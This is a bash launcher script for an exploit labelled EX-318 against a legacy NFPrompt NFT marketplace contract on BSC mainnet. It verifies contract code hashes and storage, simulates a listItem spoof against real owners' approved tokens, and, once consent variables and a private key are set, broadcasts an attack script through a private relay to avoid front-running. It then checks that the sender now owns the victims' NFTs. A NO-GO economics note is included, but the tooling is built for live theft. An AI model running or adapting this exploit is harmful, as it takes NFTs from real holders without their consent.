#!/usr/bin/env bash
# EX-318 NFPrompt legacy marketplace spoof — guarded launcher.
# VERDICT: NO-GO (no observable exit for NFPrompt NFTs; realizable value $0).
# Default mode is --dry-run: preflight + pinned fork simulation, no key needed.
# Broadcast is double-gated and requires a private BSC RPC + explicit env consent.
set -euo pipefail
cd "$(dirname "$0")"

MODE="${1:---dry-run}"
if [[ "$MODE" != "--dry-run" && "$MODE" != "--broadcast" ]]; then
  echo "Usage: $0 [--dry-run|--broadcast]" >&2
  exit 2
fi

RPC_URL="${RPC_URL:?set RPC_URL to a BSC mainnet RPC (chain id 56)}"
LEGACY="0x203B859Fc25E3b2A4E051B7524C7EC9733eA29E4"
PATCHED="0x2239cd9e6487ce40A74d589647Ed395f5c2092a1"
PAUSED="0xfb8cd07ab53b18834491f5ce276e62725c0199cb"
NFT="0x4cb680a2589d742c30556e359a352f9C511EeF54"
V2="0x27b0F2B249D48a0f48ae874646267872Dc209EDe"
SAFE="0x9071CbbC6cF6AC7dE7cbAA5161878a6E3f902007"
EXPECTED_LEGACY_HASH="0xa33926bf05d7b41df1e6039a90c0f48a5e53ad1ed34613d3abe42ae64ea37525"
EXPECTED_PATCHED_HASH="0xa6c9206739bdf3d252ff974ad8545e353ea4e2c0a88c30333fabfa510b90ad97"
EXPECTED_NFT_HASH="0x3dca2f9ee91963bf4ea23891dd6620d667a0b657acc65fc7719fdf541aa4a474"
PINNED_BLOCK="${PINNED_BLOCK:-142281351}"
FORK_BLOCK="${FORK_BLOCK:-$PINNED_BLOCK}"
TOKEN_IDS="${TOKEN_IDS:-8,10}"

chain_id=$(cast chain-id --rpc-url "$RPC_URL")
if [[ "$chain_id" != "56" ]]; then
  echo "ABORT: chain id=$chain_id expected 56 (BSC)" >&2
  exit 1
fi

for pair in "$LEGACY:$EXPECTED_LEGACY_HASH:legacy" "$PATCHED:$EXPECTED_PATCHED_HASH:patched" "$NFT:$EXPECTED_NFT_HASH:nft"; do
  IFS=: read -r addr expected name <<<"$pair"
  actual=$(cast keccak "$(cast code "$addr" --rpc-url "$RPC_URL")")
  if [[ "$actual" != "$expected" ]]; then
    echo "ABORT: $name codehash mismatch $actual expected $expected" >&2
    exit 1
  fi
done

# Storage layout on 0x203b: slot2=(beneficiary<<96)|uint96 fee; slot3=(marketStatus bit160)|admin.
slot2=$(cast storage "$LEGACY" 2 --rpc-url "$RPC_URL")
slot3=$(cast storage "$LEGACY" 3 --rpc-url "$RPC_URL")
python3 - "$slot2" "$slot3" <<'PY'
import sys
slot2=int(sys.argv[1],16); slot3=int(sys.argv[2],16)
benef="0x"+format(slot2>>96,"040x")
fee=slot2 & ((1<<96)-1)
admin="0x"+format(slot3 & ((1<<160)-1),"040x")
status=(slot3>>160)&1
print(f"  legacy beneficiary={benef} fee={fee} admin={admin} marketStatus={status}")
if benef.lower()!="0x9071cbbc6cf6ac7de7cbaa5161878a6e3f902007": raise SystemExit("ABORT: beneficiary changed")
if fee != 250: raise SystemExit("ABORT: marketFee changed")
if status != 1: raise SystemExit("ABORT: marketStatus false")
PY

block=$(cast block-number --rpc-url "$RPC_URL")
gas_price=$(cast gas-price --rpc-url "$RPC_URL")
echo "EX-318 preflight"
echo "  chain_id=$chain_id latest_block=$block fork_block=$FORK_BLOCK pinned_reference=$PINNED_BLOCK"
echo "  legacy=$LEGACY codehash=OK beneficiary_safe=$SAFE threshold=2/3"
echo "  gas_price_wei=$gas_price token_ids=$TOKEN_IDS"

# Validate every target token: owner exists, approval to 0x203b live, listItem eth_call succeeds,
# patched legacy rejects the same spoof.
IFS=',' read -ra IDS <<<"$TOKEN_IDS"
for rawid in "${IDS[@]}"; do
  id=$(echo "$rawid" | tr -d '[:space:]')
  [[ -z "$id" ]] && continue
  owner=$(cast call "$NFT" "ownerOf(uint256)(address)" "$id" --rpc-url "$RPC_URL" | awk '{print $1}')
  approved=$(cast call "$NFT" "isApprovedForAll(address,address)(bool)" "$owner" "$LEGACY" --rpc-url "$RPC_URL" | awk '{print $1}')
  if [[ "$approved" != "true" ]]; then
    echo "ABORT: token $id owner $owner is no longer approved to legacy 0x203b" >&2
    exit 1
  fi
  if ! cast call "$LEGACY" "listItem(address,address,uint256,uint256)" "$NFT" "$owner" "$id" 1 --from 0x000000000000000000000000000000000000dEaD --rpc-url "$RPC_URL" >/dev/null 2>&1; then
    echo "ABORT: legacy listItem eth_call failed for token $id" >&2
    exit 1
  fi
  if cast call "$PATCHED" "listItem(address,address,uint256,uint256)" "$NFT" "$owner" "$id" 1 --from 0x000000000000000000000000000000000000dEaD --rpc-url "$RPC_URL" >/dev/null 2>&1; then
    echo "ABORT: patched 0x2239 unexpectedly accepted listItem spoof" >&2
    exit 1
  fi
  echo "  token=$id owner=$owner approved_legacy=true legacy_listItem=SIM_OK patched_listItem=REVERT_OK"
done

echo "  ECONOMICS: NO-GO — no observable exit/bid for NFPrompt NFTs; paper asks are stale; realizable value \$0."
echo "  If a sale existed at 0.01 BNB/token, 2-token gross would be ~\$9.13 before gas (~\$0.023); not realizable."

if [[ "$MODE" == "--dry-run" ]]; then
  echo "  mode=DRY_RUN (no key, no broadcast). Running pinned fork test..."
  FOUNDRY_OUT="${TMPDIR:-/tmp}/ex318_forge_out" FOUNDRY_CACHE_PATH="${TMPDIR:-/tmp}/ex318_forge_cache" \
    RPC_URL="$RPC_URL" FORK_BLOCK="$FORK_BLOCK" \
    forge test --match-path test/EX318Fresh.t.sol -vv
  echo "DRY-RUN complete. No transaction broadcast."
  exit 0
fi

: "${PRIVATE_KEY:?set PRIVATE_KEY in env for --broadcast}"
if [[ "${CONFIRM_BROADCAST:-}" != "YES_I_UNDERSTAND_EX318" ]]; then
  echo "ABORT: set CONFIRM_BROADCAST=YES_I_UNDERSTAND_EX318" >&2
  exit 1
fi
if [[ "${ACKNOWLEDGE_NO_GO:-}" != "YES_I_UNDERSTAND_EX318_NO_MARKET" ]]; then
  echo "ABORT: NO-GO package. Set ACKNOWLEDGE_NO_GO=YES_I_UNDERSTAND_EX318_NO_MARKET only if you have an independent verified buyer." >&2
  exit 1
fi
: "${PRIVATE_RPC_URL:?set PRIVATE_RPC_URL to a private BSC relay/own node (bloXroute BSC / BlockRazor / own node), chain id 56}"
bchain=$(cast chain-id --rpc-url "$PRIVATE_RPC_URL")
if [[ "$bchain" != "56" ]]; then
  echo "ABORT: PRIVATE_RPC_URL chain id=$bchain expected 56" >&2
  exit 1
fi
if [[ "$PRIVATE_RPC_URL" == *"bsc-dataseed"* || "$PRIVATE_RPC_URL" == *"publicnode"* ]]; then
  echo "ABORT: PRIVATE_RPC_URL looks like a public mempool RPC; use a private relay or own node to avoid copycat front-running." >&2
  exit 1
fi

TOKEN_IDS="$TOKEN_IDS" FOUNDRY_OUT="${TMPDIR:-/tmp}/ex318_forge_out" FOUNDRY_CACHE_PATH="${TMPDIR:-/tmp}/ex318_forge_cache" \
  forge script script/EX318Attack.s.sol:EX318Attack --rpc-url "$PRIVATE_RPC_URL" --broadcast -vvvv
echo "BROADCAST complete. Verify ownerOf(tokenIds)==sender, then DO NOT list into an illiquid book without a buyer."
